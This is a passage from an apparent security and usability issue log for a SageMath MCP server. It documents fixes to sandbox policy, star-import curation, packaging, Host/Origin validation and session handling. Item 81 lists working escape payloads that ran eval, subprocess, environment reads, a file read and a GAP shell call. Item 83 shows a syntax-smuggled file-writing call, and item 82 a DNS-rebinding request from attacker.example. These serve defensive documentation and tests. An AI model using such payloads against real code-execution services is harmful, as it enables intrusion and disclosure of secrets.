  The inexact leaf (`RR(1)`) is found inside a `== True`, a lambda body or a
  predicate receiver alike. Exact claims are untouched (their sub-expressions
  are exact), including exact predicates wrapped in `== True`.
- `_is_inexact` no longer flags a value whose `parent()` is not a real number
  ring: a symbolic function's `parent()` is its own class, whose `is_exact()`
  raises, and the old `except: return True` called every `sin`/`cos`/`is_prime`
  inexact. A no-parent or ring-less value is not a machine float.
- `_comparison_sides` and `_exactness_probe_sources` use
  `ast.get_source_segment`, which is character-correct (and keeps `^`), so Greek
  and other non-ASCII claims survive.

### How to verify

`tests/test_verify.py`, real Sage: the `== True` and lambda wrappers are
`supported/float_comparison`; `is_prime(7)`, `is_prime(7) == True`,
`sin(x)^2 + cos(x)^2 == 1`, `sqrt(2) != 3/2`, `integral(sin(x)/x,x,0,oo)==pi/2`
and `α == α` / `α^2 - 2*α + 1 == (α - 1)^2` are `proved`. 34 verify tests pass;
`_comparison_sides`/`_exactness_probe_sources` unit tests cover the operator,
the `^` substring, the Greek segment and the probe hit.

### Status

Fixed 2026-09-07; found by an external review at a3c6459. Builds on items 71/73.

## 76. Warm-pool ceiling breaks when the reclaiming request is cancelled — medium — DONE

### What

The round-3 reclamation (item 74) ran the reclaimed worker's shutdown inline in
the requesting coroutine: `get` did `await self._reclaim_refill(victim, spare)`.
When that request was cancelled mid-cleanup -- `get("B")` cancelled while the
worker was still shutting down -- the cleanup died with its waiter, the spare
was never dropped from `_warm_in_flight`, and the worker stayed alive. A later
`get("C")` then found the spare still counted but no reclamation making
progress and started a third worker: three live processes for a ceiling of two.

### Fix

Reclamation is now MANAGER-owned, not waiter-owned, so it survives cancellation
of whoever asked for it:

- `_start_reclaim(task, spare)` cancels the refill and launches
  `_reclaim_refill` as a tracked task in `_reclaim_tasks`, returning it.
- `get` awaits that task through `asyncio.shield`, so a cancelled request stops
  waiting but the cleanup runs on. Its spare stays in `_warm_in_flight` --
  counted by admission -- until the process has actually exited.
- The admission loop reclaims a live refill (`_warm_tasks`) or, when a
  reclamation already owns the slot, waits on `_reclaim_tasks` rather than
  overshooting. It loops only while something is reclaimable.
- `shutdown` awaits `_reclaim_tasks` too, so it never returns over a worker an
  owned reclamation is still tearing down.

### How to verify

`tests/test_warm_pool.py`, real worker subprocesses:
`test_cancelling_the_reclaimer_mid_cleanup_does_not_overshoot` cancels `get("B")`
while the reclaimed worker's shutdown is blocked, then admits `get("C")` and
asserts C waits for the freed slot (no third worker) and the reclaimed worker
exits. `test_shutdown_awaits_an_in_flight_reclamation` asserts `shutdown` blocks
on an in-flight reclamation. 15 warm-pool tests pass; 100% coverage.

### Status

Fixed 2026-09-07; found by an external review at a3c6459. Completes item 74.
`SAGEMATH_MCP_WARM_POOL_SIZE=0` remains the interim mitigation for conservative
deployments and is not otherwise needed.

## 77. Clean-as-a-whole cost three modules their mathematics for one re-exported helper — usability — DONE

### Symptom

The largest remaining block of corpus refusals was `'X' is not a name this
server offers`: 1,642 in-scope examples over 367 distinct names. Ranked by the
star import the block had already written --
`scripts/analyse_corpus_refusals.py`, added here -- three modules accounted for
399 of them:

| refusals | module |
| ---: | --- |
| 217 | `sage.matroids.advanced` |
| 146 | `sage.combinat.matrices.latin` |
| 36 | `sage.graphs.generators.distance_regular` |

All three are Sage's own public entry point for their area; `from
sage.matroids.advanced import *` is how the SageMath documentation reaches
`BasisMatroid`, `MinorMatroid` and the rest. None was admitted, because each
screened dirty -- and each for exactly one or two names that are not
mathematics at all:

- `sage.matroids.advanced` re-exports `lazy_import`
- `sage.combinat.matrices.latin` re-exports `libgap`
- `sage.graphs.generators.distance_regular` re-exports `LazyImport` and `libgap`

Clean-modules-only (item 60) then failed the module whole, so a caller lost
every matroid class to an import helper sitting next to them.

### Cause

`_star_export_screen` had one carve-out -- a re-exported *module object* is
dropped rather than failing the module (item 63) -- and nothing else. The
justification for that carve-out was that a module is the only pivot, so
dropping it is safe while everything else stays clean-as-a-whole. The same
argument covers a re-exported name that is *already refused on every other
path*: the namespace scrub deletes `lazy_import` and `libgap` from the
namespace at worker start, and the validator refuses both by name. Dropping one
from a star expansion takes away nothing the caller had.

### Fix

`_star_export_screen` gained `expected_drops`: a *permission*, per module,
declared in the generator's curated `CANDIDATE_MODULES`.

- A dangerous name **in** the set is dropped from the expansion.
- A dangerous name **outside** it still fails the module whole. This is the
  property that matters: a future Sage adding a different dangerous export to a
  listed module stops the generator with the new name rather than dropping it
  silently.
- A listed name the module does not export simply goes unused, and the
  generator says so on stderr. Exact matching was tried first and is wrong for a
  curated list shared by two runtimes: passagemath's `sage.matroids.advanced`
  re-exports no `lazy_import` at all and is clean as a whole there, so
  exactness would have thrown the module away for being *cleaner* than expected.
  Requiring it buys no safety either, since dropping a name can only remove
  something a caller might have had, never add one.
- What each runtime actually dropped is written into its own generated file as
  `STAR_EXPORT_DROPS`, and the drift test re-screens each module permitting
  exactly that. The artifact is exact even though the input is shared.

### Measured

Doctest corpus sweep, SageMath 10.9, before and after:

| | before | after |
| --- | ---: | ---: |
| accepted | 370,492 | 370,837 |
| refused | 3,936 | 3,591 |
| `not a name this server offers` | 1,642 | 1,296 |
| acceptance (in-scope) | 98.9488% | **99.0409%** |

345 more of SageMath's own documented examples run, and the target bucket falls
by 346. The passagemath lane measures the same gain on its own corpus: 362,728
→ 363,073 accepted, 3,566 → 3,221 refused, 99.03% → **99.1207%**. It reaches the
same place by a slightly different route -- `sage.matroids.advanced` re-exports
no `lazy_import` there and is clean as a whole, so its permission goes unused
and the generator says so.

### How to verify

Against real Sage, in the container:

- `tests/test_math_coverage.py::test_a_star_import_with_a_reviewed_drop_computes`
  star-imports each of the three and computes with it -- a matroid's rank, a
  back-circulant Latin square, an isotopism's order, and that the Gosset graph is
  distance-regular. Validation alone would not catch a screened name that is a
  lazy stub; these evaluate.
- `tests/test_math_coverage.py::test_a_dropped_name_is_still_refused_after_its_star_import`
  runs the star imports and then asserts `lazy_import`, `libgap`,
  `lazy_import(...)` and `libgap.eval(...)` are all still refused. If either
  stopped being refused the drop would be a hole.
- `tests/test_sage_worker.py` covers the screen itself: a permitted drop keeps
  the mathematics and reports what it dropped; a *second*, unlisted danger fails
  the module whole; an unused permission changes nothing; and the drop works on
  all three failure branches (name, write-prefix, home module).
- `tests/test_integration.py::test_the_star_exports_match_this_sage` re-screens
  every listed module with its recorded drops.
- Full integration suite in the Sage container: 1,273 passed. Unit suite at 100%
  coverage.

### Status

Fixed 2026-09-16. `sage.libs.ecl` remains excluded by curation despite screening
clean -- `EclObject` evaluates Lisp, which no screen can see -- and this change
does not alter that: curation, not the screen, is what keeps it out.

## 78. Second pass over the star-import ranking — usability — DONE

### Symptom

Item 77 took the three largest entries off the same ranking and left the tail.
`scripts/analyse_corpus_refusals.py` re-run on `main` afterwards showed the
remaining `'X' is not a name this server offers` bucket at 1,296, spread thin:
no module worth more than 31 examples, and about thirty modules worth anything
at all.

### Fix

Eighteen more modules added to `CANDIDATE_MODULES`, each screening clean as a
whole with no drop needed, each mathematics rather than scaffolding. The
largest are `sage.tests.arxiv_0812_2725` (31 — the k-distant crossing number
computations from the paper it is named for),
`sage.combinat.designs.gen_quadrangles_with_spread` (16),
`sage.manifolds.operators` (15 — `grad`, `div`, `curl`, `laplacian`,
`dalembertian`, which a caller reaches for and `sage.all` does not re-export),
`sage.structure.set_factories` and its example module (14 each), and
`sage.typeset.symbols` (12). The rest are single-digit: toric varieties and
Chow groups, exterior-algebra Gröbner strategies, combinatorial species,
superpartitions, transversal matroids and gammoids, spinor genera, the Mathieu
hexad game, cyclic sieving, graded free modules, and one more pbori module.

### What was deliberately left out

Curation, not the screen, keeps these out, and the reasoning is recorded in the
candidate list so the next pass does not re-litigate it:

| refusals | module | why it stays refused |
| ---: | --- | --- |
| 98 | `sage.misc.explain_pickle` | pickle machinery |
| 87 | `sage.libs.ecl` | `EclObject` evaluates Lisp (item 60's standing exclusion) |
| 39 | `pickle`, `copyreg` | pickle machinery, and not Sage modules |
| 30 | `sage.misc.sageinspect` | **screens clean**; reads source files and returns filesystem paths, which is introspection the policy withholds |
| 17 | `gmpy2` | not a Sage module |
| 9 | `sage.interfaces.rubik` | spawns an external program |
| 21 | `sage.symbolic.random_tests`, `sage.misc.benchmark`, `sage.structure.list_clone_timings{,_cy}` | Sage's own test and timing scaffolding; admitting them would raise the corpus number without giving a caller anything to compute with |
| 3 | `sage.misc.nested_class` | **screens clean**; exports `nested_pickle` and `modify_for_nested_pickle` |
| 3 | `sage.structure.richcmp` | comparison infrastructure, not mathematics |

The three that screen clean and are excluded anyway are the point: the screen is
a floor, not the decision.

### Measured

Doctest corpus sweep, SageMath 10.9:

| | after item 77 | after item 78 |
| --- | ---: | ---: |
| accepted | 370,837 | 370,966 |
| refused | 3,591 | 3,462 |
| `not a name this server offers` | 1,296 | 1,167 |
| acceptance (in-scope) | 99.0409% | **99.0754%** |

129 rather than the 157 the ranking suggested, because a block that
star-imports one of these often refuses for a second, unrelated reason too. The
passagemath lane measures the same gain on its own corpus: 363,073 → 363,202
accepted, 3,221 → 3,092 refused, 99.1207% → **99.1559%**.

### How to verify

`tests/test_math_coverage.py::test_the_second_pass_star_imports_compute`
evaluates a sample against real Sage rather than only validating it: the
gradient of a scalar field on Euclidean 3-space lands in the right module, the
cycle species' generating series has the coefficient it should, a superpartition
reports the bosonic and fermionic degrees Sage computes, and a gammoid built
from a digraph has rank 1. `test_the_star_exports_match_this_sage` re-screens
all 37 listed modules. Full integration suite in the Sage container: 1,274
passed. Unit suite at 100% coverage.

### Status

Fixed 2026-09-17. The bucket this worked through is now mostly boundaries
rather than gaps, so a third pass is not worth its review time on the present
evidence: what remains is pickle machinery, the Lisp evaluator, the external
interfaces, and names the corpus binds in a docstring's own surrounding code.

## 79. The published sdist could not build a wheel — high — DONE

### Symptom

Found within minutes of submitting the conda-forge recipe
(conda-forge/staged-recipes#34875), because conda-forge always builds from the
sdist and nothing here ever had:

```
FileNotFoundError: Forced include not found: $SRC_DIR/src/sagemath_mcp/py.typed
error: metadata-generation-failed
```

Every release since the typing marker was added shipped an sdist that cannot be
built from. That breaks `pip install --no-binary :all: sagemath-mcp`,
conda-forge, and any distribution packaging from source. The wheel on PyPI was
always fine, which is why nobody noticed: CI builds it from the *repository*,
where `src/` exists.

### Cause

`packages = ["src/sagemath_mcp"]` was set on `[tool.hatch.build]`, which applies
to **every** target, not just the wheel. On the sdist target it rewrites
`src/sagemath_mcp` to `sagemath_mcp`, so the sdist's layout stopped matching the
`src/...` paths in `pyproject.toml` that the build then reads back.

The second failure is the one worth remembering. Removing the wheel's
`force-include` makes the build *succeed* — and produce a wheel containing only
`.dist-info`, with no code at all. Measured: 5 files, none of them Python. That
wheel installs cleanly and every import fails at run time. A green build is not
evidence that a wheel has anything in it.

### Fix

- `packages` moved to `[tool.hatch.build.targets.wheel]`, so the rewrite applies
  to the wheel alone.
- The sdist target uses `only-include`, which keeps every path where it is, so
  the sdist *is* the source tree and round-trips.
- `hatchling` added to the `dev` extra, so the new test can build with
  `--no-isolation` rather than skipping. A guard that skips in CI is not a guard.

The rebuilt wheel has a **file list identical** to the released 0.8.1 wheel, so
the fix changes the sdist and nothing else.

### How to verify

`tests/test_sdist_roundtrip.py` builds the sdist and then a wheel *from that
sdist*, and looks inside: the sdist keeps `src/`, the wheel carries at least 20
modules plus `server.py` and `security.py`, `py.typed` survives, and the console
script is declared. Reverting `pyproject.toml` to the old configuration makes it
fail with the exact conda-forge error, which is how the guard was proven rather
than assumed.

### Status

Fixed 2026-09-17. The conda-forge recipe pins the 0.8.1 sdist and therefore
cannot build until a release ships this; the submission is blocked on that, not
on review.

## 80. Six more modules were dirty for one helper each, and item 78 missed them — usability — DONE

### Symptom

Item 78 closed with "a third pass is not worth its review time on the present
evidence: what remains is mostly boundaries rather than gaps." That conclusion
was wrong, and wrong in an instructive way.

It was measured by re-screening the candidate ranking and seeing which modules
came back **clean**. It never asked why the ones that came back **dirty** were
dirty. Six of them fail on exactly one re-exported helper:

| refusals | module | the single blocking name |
| ---: | --- | --- |
| 12 | `sage.data_structures.stream` | `lazy_import` |
| 10 | `sage.combinat.partition_algebra` | `lazy_import` |
| 9 | `sage.combinat.knutson_tao_puzzles` | `lazy_import` |
| 5 | `sage.rings.qqbar` | `lazy_import` |
| 5 | `sage.rings.complex_mpc` | `pari` |
| 5 | `sage.rings.polynomial.toy_buchberger` | `get_verbose` |

That is the case item 77 built the per-module drop permission for, and it was
simply never applied to them.

### Fix

The six are admitted with `expected_drops`. Two of the dropped names are new
shapes: `pari`, denylisted outright, and `get_verbose`, denylisted by provenance
because a sibling in `sage.misc.verbose` writes to a caller-chosen path. Both
are refused by the validator and deleted from the namespace by the scrub, so
dropping either takes nothing a caller had — the same argument `lazy_import`
and `libgap` already stand on.

`sage.rings.qqbar` is the one worth naming: 102 exported names of algebraic
number theory, previously unreachable because of one import helper.

### What is still excluded, and why

`sage.combinat.designs.ext_rep` (9) would need only `tmp_filename` and
`dump_to_tmpfile` dropped, and is **not** admitted. That module's purpose is
reading design data out of files and URLs, so it is the filesystem boundary
rather than mathematics sitting behind an import helper — the same call
`sage.misc.sageinspect` got in item 78. The large remaining blocks are
unchanged: `sage.misc.explain_pickle` (98) and `pickle`/`copyreg` (39),
`sage.libs.ecl` (87), `sage.interfaces.rubik` (9), and `gmpy2` (17), which is
not a Sage module.

### Measured

| | after item 78 | after item 80 |
| --- | ---: | ---: |
| accepted | 370,966 | 371,012 |
| refused | 3,462 | 3,416 |
| acceptance (in-scope) | 99.0754% | **99.0877%** |

46 examples, which is what was predicted before the work started rather than
after. The passagemath lane reads the same gain on its own corpus: 363,202 →
363,248 accepted, 3,092 → 3,046 refused, 99.1559% → **99.1684%**.

### How to verify

`tests/test_math_coverage.py::test_the_third_pass_star_imports_compute` runs
each new shape against real Sage: the minimal polynomial of an algebraic square
root, a 100-bit complex absolute value, the cardinality of a set-partition
algebra basis — then asserts `pari`, `pari(2).isprime()`, `lazy_import` and
`get_verbose` are all still refused afterwards. `test_the_star_exports_match_this_sage`
re-screens all 43 listed modules with their recorded drops.

### Status

Fixed 2026-09-19. The lesson is the method, not the modules: "which candidates
screen clean" and "which candidates could be made clean" are different
questions, and only the second one finds this.

## 81. Caller code executed arbitrary Python through the `sage` module tree — critical — DONE

### Symptom

Found by an adversarial security review on 2026-09-19 and verified against real
SageMath 10.9 before anything was changed. Every one of these **ran**:

```python
sage.misc.lazy_import.LazyImport('builtins', 'eval')('6*7')                  # 42
sage.misc.lazy_import.LazyImport('os', 'getpid')()                           # a real PID
sage.misc.lazy_import.LazyImport('subprocess', 'run')                        # the callable
sage.misc.lazy_import.LazyImport('builtins','open')('/etc/hostname').read()  # file contents
sage.misc.lazy_import.LazyImport('os', 'environ')                            # the environment
sage.libs.gap.libgap.libgap.Exec('true')                                     # a shell
```

Arbitrary evaluation, arbitrary imports, subprocess access, file reads and
environment disclosure — the whole point of the AST policy, defeated. The bare
spellings (`LazyImport`, `libgap`, `pari`) were all correctly refused, so
deny-by-default was working exactly as designed and the dotted path walked
around it.

This mattered most on the install paths added this month: the pip extra, the
MCPB bundle and the three client one-liners all run with the user's own
privileges, and there the policy is the only boundary.

### Cause

`sage` is on the generated caller allowlist, so the whole module tree was live
in the worker. The only guard on it was `forbidden_attribute_parents`, a
hand-written list of dangerous path segments — and ten of the thirty modules
`_DANGEROUS_SAGE_MODULES` classifies as dangerous had no listed segment and no
forbidden leaf:

```
sage.misc.lazy_import   sage.misc.fpickle   sage.misc.session   sage.misc.verbose
sage.misc.call          sage.cpython.debug  sage.rings.pari_ring sage.groups.pari_group
sage.libs.gap.libgap    sage.lfunctions.dokchitser
```

The namespace scrub cannot cover this: it deletes names from the session
namespace and from `sage.all.__dict__`, never from `sage.misc` or `sage.libs`,
which are attributes of a live package object.

The comment at the top of that list already stated the intent correctly
("Blocking the import is not enough on its own: `sage` is bound in the worker
namespace"). The list simply enumerated a subset, and any list of segments is
one Sage release behind.

### Fix

A new policy field, `forbidden_attribute_roots = ("sage",)`, refused two ways:

- the **root of any attribute chain**, checked before the segment walk and
  regardless of what the caller bound (a caller-owned alias for the root was
  item 52's escape);
- the **bare name**, because what comes back is a module object and handing a
  caller one is the pivot items 61/62/63 exist to prevent. Reading it bare buys
  nothing once every attribute of it is refused.

`trusted_policy()` clears the field, because the generated prelude does
`import sage.all as _sage_ns` and reads attributes off it.

This is the rule `codegen._refuse_scrubbed_names` has applied to tool parameters
since the `sage.all.unpickle_global` bypass, for the same reason, now applied to
caller code as well.

### Measured, and priced

The corpus sweep fell **99.0877% → 98.8340%**, about 950 examples, against an
enforced floor of 98.50%. The passagemath lane reads the same shape on its own
corpus: 99.1684% → **98.9159%**, 925 examples. That is the cost of the fix and it is declared rather
than absorbed: the rule has its own entry in `DELIBERATE_RULES` with a ceiling,
so a future regression shows up as this rule firing more often.

It is a **boundary, not a gap**. Every refused example has a direct spelling —
`exp(1)` rather than `sage.functions.log.exp(1)` — and the refusal message names
it. The same category as the external CAS interfaces, which cost more.

### How to verify

`tests/test_security_bypass.py::test_a_sage_rooted_chain_is_refused` runs all
thirteen payloads above through the validator; each one executed before the fix.
`test_the_sage_root_refusal_names_the_alternative` pins the message, and
`test_trusted_generated_code_may_still_reach_sage` pins that the prelude still
works. Two existing tests were amended rather than deleted, and both now
document the boundary: `test_ordinary_sage_attribute_use_still_works` asserts the
direct spellings pass and the rooted ones do not, and
`test_a_forbidden_attribute_chain_stops_at_the_first_offending_segment` moved its
example to a non-`sage` root so the segment walk is still covered.

Verified end to end in the Sage container: all ten live payloads refused, full
integration suite 1,300 passed, unit suite at 100% coverage.

### Status

Fixed 2026-09-19. The lesson is the shape, not the list: enumerating dangerous
segments under a reachable root cannot be completed, and the root is the only
thing there is a finite number of.

## 82. Loopback is not a boundary against a browser: no `Host`/`Origin` validation — high — DONE

### Symptom

The HTTP transports accepted any `Host` and any `Origin`. Verified against a
running server before the fix:

```
POST /mcp   Host: attacker.example   Origin: https://attacker.example   -> 200
```

and the whole chain completed under that foreign host — `initialize`, then
`notifications/initialized`, then a `tools/call` that reached the evaluator.

### Why it matters here more than elsewhere

The stated mitigation throughout this document was "bind to loopback, because
there is no authentication". Loopback stops another *machine*; it does not stop
a *page* the user is already looking at. A page served from a domain whose DNS
rebinds to `127.0.0.1` reaches this server as same-origin: no preflight, and
the response body is readable. On the configuration the README recommends that
is arbitrary Sage evaluation and full result disclosure from a drive-by page.

Running locally with no authentication is a deliberate, supported posture for
this project. That makes this worse rather than excusable: there is no second
line behind the bind. The threat model never mentioned rebinding, `Origin` or
`Host` — grepped across every document, the only hits were unrelated uses of the
word "rebind" about variable names.

### Fix

`main()` now passes `host_origin_protection="auto"` to the HTTP transports.

`"auto"`, not `True`, and the distinction was measured rather than assumed. The
guard validates only when the connection **arrives** over loopback:

| bind | reached via | foreign `Host` |
| --- | --- | ---: |
| `127.0.0.1` | loopback | 421 |
| `0.0.0.0` | loopback | 421 |
| `0.0.0.0` | the machine's own address | 200 |

So the container and the Helm deployment, where traffic arrives on a real
address, are untouched. The one shape that needs configuration is a reverse
proxy talking to this server over localhost while forwarding its own `Host`:
`FASTMCP_HTTP_ALLOWED_HOSTS` covers it, and `SECURITY.md` now says so.

### How to verify

On shipped defaults with no environment variables set: a foreign `Host` gets
421, a normal client gets 200, and `/health` still answers 200.
`tests/test_auth.py::test_the_http_transport_asks_for_host_and_origin_protection`
pins the setting and pins `"auto"` specifically, because `True` would break
deployments behind a proxy;
`test_the_threat_model_documents_the_rebinding_defence` pins the documentation,
so the control cannot be removed later as unexplained noise.

### Status

Fixed 2026-09-19. Found by the same review as item 81.

## 83. Sage-only syntax smuggled a `sage` chain past the fragment screen — high — DONE

### Symptom

Item 81 refused `sage`-rooted chains in caller code, and
`codegen._refuse_scrubbed_names` had refused them in *parseable* tool
parameters since the `sage.all.unpickle_global` bypass. Both gates were walked
around by wrapping the chain in syntax that is not valid Python:

```
sage.misc.latex.png(1, '/tmp/x.png')        -> refused  (parses; AST path fires)
[sage.misc.latex.png(1, '/tmp/x.png')..1]   -> ACCEPTED (does not parse)
```

Accepted by `_encode_literal` *and* `_validated_expression`, then interpolated
into a template and evaluated by `sage_eval` under `trusted_policy()`. Sage
preparses `[X..1]` into `ellipsis_range(X, Ellipsis, Integer(1))`, so `X` is
called; the `TypeError` that follows is irrelevant, the side effect has already
happened. Confirmed reaching the evaluator through a real tool call — it
stopped only because this container has no `latex` binary.

### Cause

`_validated_expression` parses the fragment and hands it to the AST path. Sage
has syntax Python does not (`[a..b]`, `R.<x>`), so a legitimate fragment can
fail to parse; those fall through to `_screen_unparseable_fragment`, a token
screen that deliberately mirrors the AST path's checks.

It mirrored two of the policy's sets — `forbidden_call_names` and
`forbidden_attribute_parents` — and item 81 had added a third,
`forbidden_attribute_roots`, which it did not mirror. `lazy_import` was caught
because it is separately on the scrub list; `sage` was not on any of them.

### Fix

`always_forbidden` now includes `forbidden_attribute_roots`. One line, and it
restores the property the screen is built on: *whatever the AST path refuses in
any position, the token screen refuses too.*

### How to verify

`tests/test_codegen.py::test_the_token_screen_refuses_a_sage_root_like_the_ast_path_does`
asserts both spellings are refused by both gates, and
`test_the_token_screen_still_accepts_ordinary_sage_only_syntax` asserts the
screen has not started refusing what it exists to allow — `[1..5]` and
`[1,3..11]` still pass. Verified against real Sage in the container, and the
full integration suite passes (1,304).

No corpus cost: this gate is on tool parameters, not on caller code.

### Status

Fixed 2026-09-19. Third and last of the escape-shaped findings from the
2026-09-19 review. The lesson is the coupling: the token screen mirrors the AST
path by hand, so a new policy set is two edits, not one. A test now fails if
they drift on this one.

## 84. `reset_sage_session` was undone by journal replay, and the token leaked on cancellation — medium — DONE

Two findings from the 2026-09-19 review, both in the session surface, fixed
together.

### 84a. Reset did not clear state when persistence is on

`reset()` cleared `_code_journal` in memory and left the file on disk. `get()`
restores from disk whenever the in-memory journal is empty, and **every**
worker-backed tool call goes through `get()` — so the next call replayed the
statements the caller had just asked to discard, including any flagged
`trusted`, with no signal that it had happened.

Reproduced with the sequence a persisted deployment actually takes: evaluate,
stop (journal written), reconnect (replayed, intended), **reset**, next call →
the value is back.

```
after reconnect   -> 4242
after reset+get   -> 4242
```

The tool is annotated `DISCARDS` and documented as clearing state. Someone who
resets specifically to drop sensitive intermediates got them back one call
later.

**Fix.** `reset()` now deletes the persisted journal as well, legacy paths
included — `existing_journal_path` falls back to those on restore, so leaving
one behind would reopen the same hole.

A related inconsistency is left alone deliberately: `cancel()` and the timeout
path destroy the namespace but keep the journal, which matches their documented
wording ("variables discarded") even though the two paths disagree about what
the journal means. **Revisited in item 103:** keeping the journal is what
made that wording false once the journal was replayed, and both paths now
clear it.

### 84b. The workspace token reached an MCP notification

`evaluate_sage`'s cancellation path interpolated its raw `session` argument:

```python
await ctx.warning(f"Sage evaluation cancelled; session '{session}' restarted")
```

Since workspace handles landed, that argument may be the `wsk_…` bearer
credential. Item 70 introduced the masking helper and routed the lifecycle
tools through it; `evaluate_sage` takes the same argument and was not included.
It was the only raw interpolation left in the tool surface.

**Fix.** The helper moved from `tools/session.py` to `text.py`, which is where
strings shared between tool modules belong, and `evaluate_sage` uses it.

**Why it was missed, and what stops it recurring.** Item 70's regression test
iterated a hand-written list of four tools. A hand-written list is exactly what
failed. The new test reads the tool sources and fails on any `{session}`
interpolation that is not masked, so a tool added later is covered whether or
not anyone remembers.

### How to verify

`tests/test_session.py::test_reset_clears_the_persisted_journal_too` runs the
full sequence and asserts both that the file is gone and that a fresh `get()`
does not resurrect the value.
`tests/test_workspace_handles.py::test_no_tool_interpolates_a_raw_session_argument`
scans every tool module. Integration suite 1,306 passed; unit suite at 100%
coverage.

### Status

Fixed 2026-09-19.

## 85. The star-export screen judged the proxy, not the object — medium — DONE

### Symptom

`_star_export_screen` inspected each exported value directly and never resolved
a `LazyImport`. A lazy import is a proxy: it is not a `ModuleType` however
module-like its target, and it proxies no `__module__`. So both of the screen's
value-based checks read it as harmless.

Confirmed against real SageMath 10.9:

```
sage.graphs.generators.distance_regular exports  codes = LazyImport('sage.coding', 'codes_catalog')
  isinstance(value, ModuleType)  -> False      # item 61's module-object drop never fires
  getattr(value, "__module__")   -> absent     # the provenance check passes unconditionally
  value._get_object()            -> module sage.coding.codes_catalog
  baked into star_exports.py     -> yes
```

So the curated star list handed a caller a **module object** — the one thing
items 61/62/63 say it must never do, and which item 63 explicitly promised
still held ("still never handing a caller a module").

The drift test could not catch it: `test_the_star_exports_match_this_sage`
re-runs the same screen, so it re-derived the same wrong answer and agreed with
the file.

### Why it was worth fixing rather than special-casing `codes`

Exploitation was contained today. The reachable graph from `codes_catalog`
stays inside `sage.coding.*`, a deep pivot to `os`/`sys` is refused by item 62,
and `codes` is independently on the allowlist so the star granted no new name.

The latent half is the reason: the provenance check was blind for **every**
lazy re-export. A lazily-imported helper whose target lives in a dangerous
module read as provenance-free and screened clean, and any future Sage version
re-exporting such a name would have been baked silently.

`_dangerous_sage_names` in the same file already resolves lazy imports, in two
places, with a comment saying exactly why ("a LazyImport reports
`sage.misc.lazy_import` as its type's module — so every provenance check in this
file classifies it as harmless"). The star screen was the one that forgot.

### Fix

Resolve `LazyImport` at the top of the per-name loop, before the module-object
drop and the provenance check, mirroring the two existing sites. Failure to
resolve is suppressed and the proxy is judged as-is, which is the conservative
direction.

### Measured

Exactly one name leaves the curated lists on each runtime — `codes`, the module
object — and nothing else moves. **No corpus cost** (98.8340%, unchanged),
because `codes` is separately on the allowlist: verified live that the star
import still works, that a graph from the module still computes, and that
`codes.HammingCode(GF(2), 3).dimension()` still answers 4.

### How to verify

`tests/test_sage_worker.py::test_star_export_screen_resolves_a_lazy_import_before_judging_it`
builds a module exporting a lazily-imported module and asserts it is dropped;
`test_star_export_screen_sees_through_a_lazy_import_to_a_dangerous_home` builds
one whose target lives in a dangerous module and asserts the whole module fails,
which is the latent half. Integration suite 1,308 passed; unit suite at 100%
coverage.

### Status

Fixed 2026-09-19.

## 86. The Helm chart was materially weaker than the Compose deployment it is described alongside — medium — DONE

### Symptom

`SECURITY.md` and `README.md` describe one container boundary covering both
Compose and the chart. Docker supplies several of those controls implicitly and
Kubernetes supplies none of them, so the chart was weaker on three counts and
the README claimed a fourth it cannot have.

| | Compose | chart, before |
| --- | --- | --- |
| seccomp | Docker's default, applied automatically | **none — pod runs Unconfined** |
| Kubernetes API token | n/a | **default ServiceAccount token projected in** |
| bearer token | documented, via environment | **no supported way to set it** |
| PID ceiling | `pids_limit: 256` | not possible in a pod spec |

The seccomp gap is the serious one: an unconfined syscall table, for a process
whose entire job is executing model-written code, in the deployment most likely
to be multi-tenant.

The API-token gap contradicts this document's own advice at two points — that
the AST policy "has been bypassed and repaired repeatedly", and that operators
should not mount sensitive paths into the worker. The chart mounted one by
default, and `readOnlyRootFilesystem` does not prevent *reading* it.

### Fix

- `seccompProfile: {type: RuntimeDefault}` on the pod security context.
- `automountServiceAccountToken: false`, exposed as a value so an operator who
  genuinely needs the token can restore it deliberately.
- An `auth.existingSecret` / `auth.secretKey` pair rendering
  `SAGEMATH_MCP_HTTP_AUTH_TOKEN` from a `secretKeyRef`. The chart never renders
  the value, so the shared secret stays out of the Deployment spec, out of
  `kubectl describe` and out of the Helm release Secret. Absent unless
  configured, because no authentication is the supported posture for a local
  run and an empty token would fail every request.
- The README sentence corrected rather than a chart field invented: Kubernetes
  has no per-pod PID limit in the pod spec, it is the node's `podPidsLimit`.
  `SECURITY.md` gained rows for the two new controls.

### How to verify

`tests/test_helm_chart.py` renders the chart with `helm template` and reads the
result, rather than grepping the template source — what matters is what lands
in the cluster. Seven tests: the three new controls, the token absent when
unconfigured, the README claim, a regression net over the controls that were
already right, and that every rendered document is valid.

An earlier version of the README test passed vacuously because the claim wraps
across a line and it searched for the unwrapped phrase; it now collapses
whitespace first. Worth recording, because a test that cannot fail is worse
than no test.

`helm lint` clean. Unit suite at 100% coverage.

### Status

Fixed 2026-09-20. Last of the eight findings from the 2026-09-19 review.

## 87. Three fail-open error paths, all introduced by items 82/84/85 — high — DONE

Found 2026-09-20 by a second, independent review of the fixes from the
2026-09-19 one. All three are mine, all landed within two days, and all three
are the same mistake: **an error path that falls back to the permissive
behaviour instead of refusing.**

### 87a. The guard was silently absent on the SSE transport

Item 82 passed `host_origin_protection="auto"` to `mcp.run(...)`. FastMCP's
`create_sse_app` never reads that keyword, so `--transport sse` -- which this
server's CLI offers -- shipped with no `Host`/`Origin` validation at all while
the other two transports had it. Measured:

```
http              guard installed: True
streamable-http   guard installed: True
sse               guard installed: False
```

A control that is silently absent on one supported transport is worse than one
absent everywhere, because the documentation says it is there.

**Fix.** `_host_origin_kwargs(transport)` returns the keyword for the two
transports that honour it, and for SSE constructs the same
`HostOriginGuardMiddleware` explicitly with the arguments the streamable path
uses. Verified: a foreign `Host` on `/sse` now gets 421 on shipped defaults.
The test asserts per transport, because the gap was invisible from the call
site -- one keyword passed for all three, honoured by two.

### 87b. A lazy import that would not resolve reverted to the blind path

Item 85 resolved `LazyImport` before judging it, wrapped in
`contextlib.suppress(Exception)`. On failure `value` stayed the **unresolved
proxy** and went straight back into the two checks that cannot see through one
-- reverting to the exact blind spot item 85 existed to close. The commit
called that "the conservative direction". It is the opposite.

Resolution failure is realistic rather than theoretical: resolving a lazy
import at generation time can hit a circular import, which happened during
this investigation.

`_dangerous_sage_names`, in the same file, gets the same situation right --
on failure it *adds* the name to the danger set.

**Fix.** Return `None`: a name that cannot be screened is not a name to admit.
Regenerating both artifact sets produces a **byte-identical** file, so failing
closed costs nothing today.

### 87c. A reset that could not delete the journal still reported success

Item 84 deleted the persisted journal under `contextlib.suppress(OSError)`. On
a read-only mount or a permissions problem the file survived, `reset_sage_session`
